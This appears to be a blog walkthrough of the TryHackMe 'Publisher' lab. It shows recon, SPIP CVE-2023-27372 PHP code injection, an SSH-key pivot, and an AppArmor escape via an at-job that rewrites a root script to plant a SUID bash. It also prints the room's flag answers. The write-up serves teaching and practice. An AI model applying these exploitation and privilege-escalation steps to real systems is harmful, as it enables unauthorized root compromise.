---
title: "TryHackMe Publisher: SPIP RCE and an AppArmor Loophole to Root"
date: 2026-12-09T19:30:00+05:30
lastmod: 2026-12-09T19:30:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-publisher/00-thumbnail.png

categories:
  - TryHackMe

tags:
  - tryhackme
  - thm
  - rooms
  - privilege escalation
  - AppArmor
  - SPIP
  - CVE-2023-27372
  - gobuster
  - Linux
  - Offensive Security

draft: false
description: "TryHackMe Publisher walkthrough: SPIP 4.2 CVE-2023-27372 RCE, a world-readable SSH key pivot, and an at-job that escapes AppArmor to abuse a SUID binary for root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Publisher |![Publisher room icon](https://cdn-images.tryhackme.com/room-icons/618b3fa52f0acc0061fb0172-1718377893997)|

Publisher is an easy TryHackMe boot-to-root that is only easy if you spot the final trick. The front half is textbook: fuzz the web root, find SPIP, fingerprint the version, fire a known CVE for a shell. The back half is the interesting part. The box wraps the normal user in an AppArmor profile so even a root-running helper cannot read the flag, and the whole room hinges on finding the one daemon that runs outside that confinement. If you liked the CMS-to-root path in [Blog](/post/thm-room-blog/) or the CVE-driven escalation in [Retro](/post/thm-room-retro/), this one adds an AppArmor twist on top.

All attack traffic in this walkthrough ran from the TryHackMe AttackBox, driven over SSH. The target is `10.10.10.10` and the attacker host is `ATTACKER` throughout.

## Task 1: Recon and the SPIP foothold

An `nmap -Pn -sC -sV` sweep shows just SSH and Apache, with a telling HTTP title.

```
  # nmap -Pn -sC -sV 10.10.10.10
  22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
  80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
  |_http-title: Publisher's Pulse: SPIP Insights & Tips
```

The index is static HTML, so the CMS lives in a subdirectory. A gobuster run finds it.

```
  # gobuster dir -u http://10.10.10.10/ -w directory-list-2.3-small.txt
  /images   (Status: 301)
  /spip     (Status: 301)  --> http://10.10.10.10/spip/
```

SPIP announces its own version in the response headers and the generator meta tag, which is all you need to pick the exploit.

```
  # curl -sI http://10.10.10.10/spip/
  Composed-By: SPIP 4.2.0 @ www.spip.net
  # curl -s http://10.10.10.10/spip/ | grep generator
  <meta name="generator" content="SPIP 4.2.0" />
```

SPIP before 4.2.1 is vulnerable to **CVE-2023-27372**, an unauthenticated PHP code injection in the `oubli` field of the password-reset form. The bug: the form value is deserialized and mishandled, so a crafted serialized string `s:<len>:"<?php system('cmd'); ?>";` runs as PHP. The exploit first scrapes the anti-CSRF token `formulaire_action_args` from the `spip_pass` page, then POSTs the payload.

{{< ad >}}

The public Exploit-DB PoC crashed on a newer urllib3 (it still references `DEFAULT_CIPHERS`), so I reimplemented the two steps in a few lines. One snag worth noting: the `oubli` value is reflected back into the page, so a naive output marker matches the reflection, not the command output. SPIP also buffers stdout, so the result is not simply prepended to the HTML. The fix is to build the delimiter at runtime so it only appears in real output, and base64 the result:

```
  # grab token, send payload, read back base64 output framed by a runtime-built delimiter
  Q=7Q7; printf "%s" "$Q$Q"; (id) | base64 -w0; printf "%s" "$Q$Q"
```

That returns clean command output and confirms the context.

```
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  /home/think/spip/spip
```

A reverse shell and any out-of-band callback both failed: outbound traffic from the target is filtered. So the inline-in-the-response channel above is what I used for the whole www-data stage.

## Task 1: Pivot to think with a world-readable key

The web process runs inside a Docker container that bind-mounts `/home/think`, which is why www-data can see the user's home. Listing it shows the trap: a private SSH key that anyone can read.

```
  # via RCE as www-data
  ls -la /home/think/.ssh
  -rw-r--r-- 1 think think 2602 Jan 10  2024 id_rsa
  cat /home/think/user.txt
  # user flag recovered
```

The **user flag** is `fa229046d44eda6a3598c73ad96f4ca5`. Read `/home/think/.ssh/id_rsa`, save it on the AttackBox, and SSH straight in as think (the target's own SSH port is reachable even though outbound is blocked).

```
  # ssh -i think_id_rsa think@10.10.10.10
  think@publisher:~$ id
  uid=1000(think) gid=1000(think) groups=1000(think)
```

## Task 1: The AppArmor loophole to root

think's login shell is not a normal shell. It is `/usr/sbin/ash`, a copy of bash wrapped in an AppArmor profile. Trying to write anywhere interesting fails:

```
  think$ echo hi > /tmp/x
  ash: /tmp/x: Permission denied
```

Reading the profile (the file itself is world-readable) explains why. It denies writes almost everywhere and only allows inheriting execution of binaries in `/usr/bin` and `/usr/sbin`.

```
  # /etc/apparmor.d/usr.sbin.ash
  deny /opt/ r,
  deny /opt/** w,
  deny /tmp/** w,
  deny /home/** w,
  /usr/bin/** mrix,
  /usr/sbin/** mrix,
  owner /home/** rix,
```

Enumeration turns up a custom SUID-root binary, `/usr/sbin/run_container`, and a world-writable script it launches.

```
  think$ ls -la /usr/sbin/run_container
  -rwsr-sr-x 1 root root 16760 /usr/sbin/run_container
  think$ objdump -d /usr/sbin/run_container   # execve("/bin/bash","-c","/opt/run_container.sh",...)
  think$ ls -la /opt/run_container.sh
  -rwxrwxrwx 1 root root 1715 /opt/run_container.sh
```

So `run_container` runs `/opt/run_container.sh` as root, and the script is `rwxrwxrwx`. The obvious plan is to overwrite the script with a payload. Two obstacles:

- The confined ash shell cannot write to `/opt` (the profile denies it).
- When ash execs `run_container`, the new process inherits the AppArmor profile (the `ix` flag means inherit), so even though it runs as root it is still confined. Reading `/root` and writing `/tmp` are denied to it.

The loophole is the hint: an unconfined bash shell. The `at` daemon runs scheduled jobs through `atd`, which is not a child of the ash profile, so an at-job runs **unconfined** as think. A quick proof: scheduling `id > /tmp/atproof` succeeds where the interactive shell was denied.

That solves both obstacles at once. An unconfined at-job can write the world-writable `/opt/run_container.sh`, and it can launch `/usr/sbin/run_container` from an unconfined parent, so the SUID binary now runs as unconfined root. One at-job does the whole thing.

```
  # scheduled via: echo '<job>' | at now
  echo '<base64 payload>' | base64 -d > /opt/run_container.sh
  echo | /usr/sbin/run_container > /tmp/rc_out 2>&1
```

The payload the root process runs:

```
  #!/bin/bash
  cat /root/root.txt > /tmp/rootflag
  cp /bin/bash /tmp/.rootbash; chmod 6755 /tmp/.rootbash
```

When atd fires the job, `run_container` executes as unconfined root, drops the flag and a SUID bash.

```
  think$ cat /tmp/rootflag
  # root flag recovered
  think$ /tmp/.rootbash -p -c id
  uid=1000(think) gid=1000(think) euid=0(root) egid=0(root) groups=0(root),1000(think)
```

The **root flag** is `3a4225cc9e85709adda6ef55d6a4f2ca`. After looting, I restored the original `/opt/run_container.sh` from a backup and removed the scratch files.

## Takeaways

- **AppArmor confinement follows the exec tree, not the UID.** A SUID-root helper launched from a confined shell inherits the confinement, so "runs as root" does not mean "can read root's files." The escape was to find a process launched by a different parent: `atd` runs jobs outside the shell's profile, so the same action that was denied interactively succeeded when scheduled. When a privesc that should obviously work gets blocked, check whether a mandatory-access-control profile is in the way before assuming the vector is wrong.
- **Blind RCE needs a thought-out output channel.** With outbound traffic filtered, no reverse shell or callback was possible, and SPIP both reflected the payload and buffered stdout. Framing the output with a delimiter built at runtime (so it cannot appear in the reflected request) and base64-encoding it gave a reliable read channel through the response body alone.

Room solved 100%: 1 task, 2 answers.
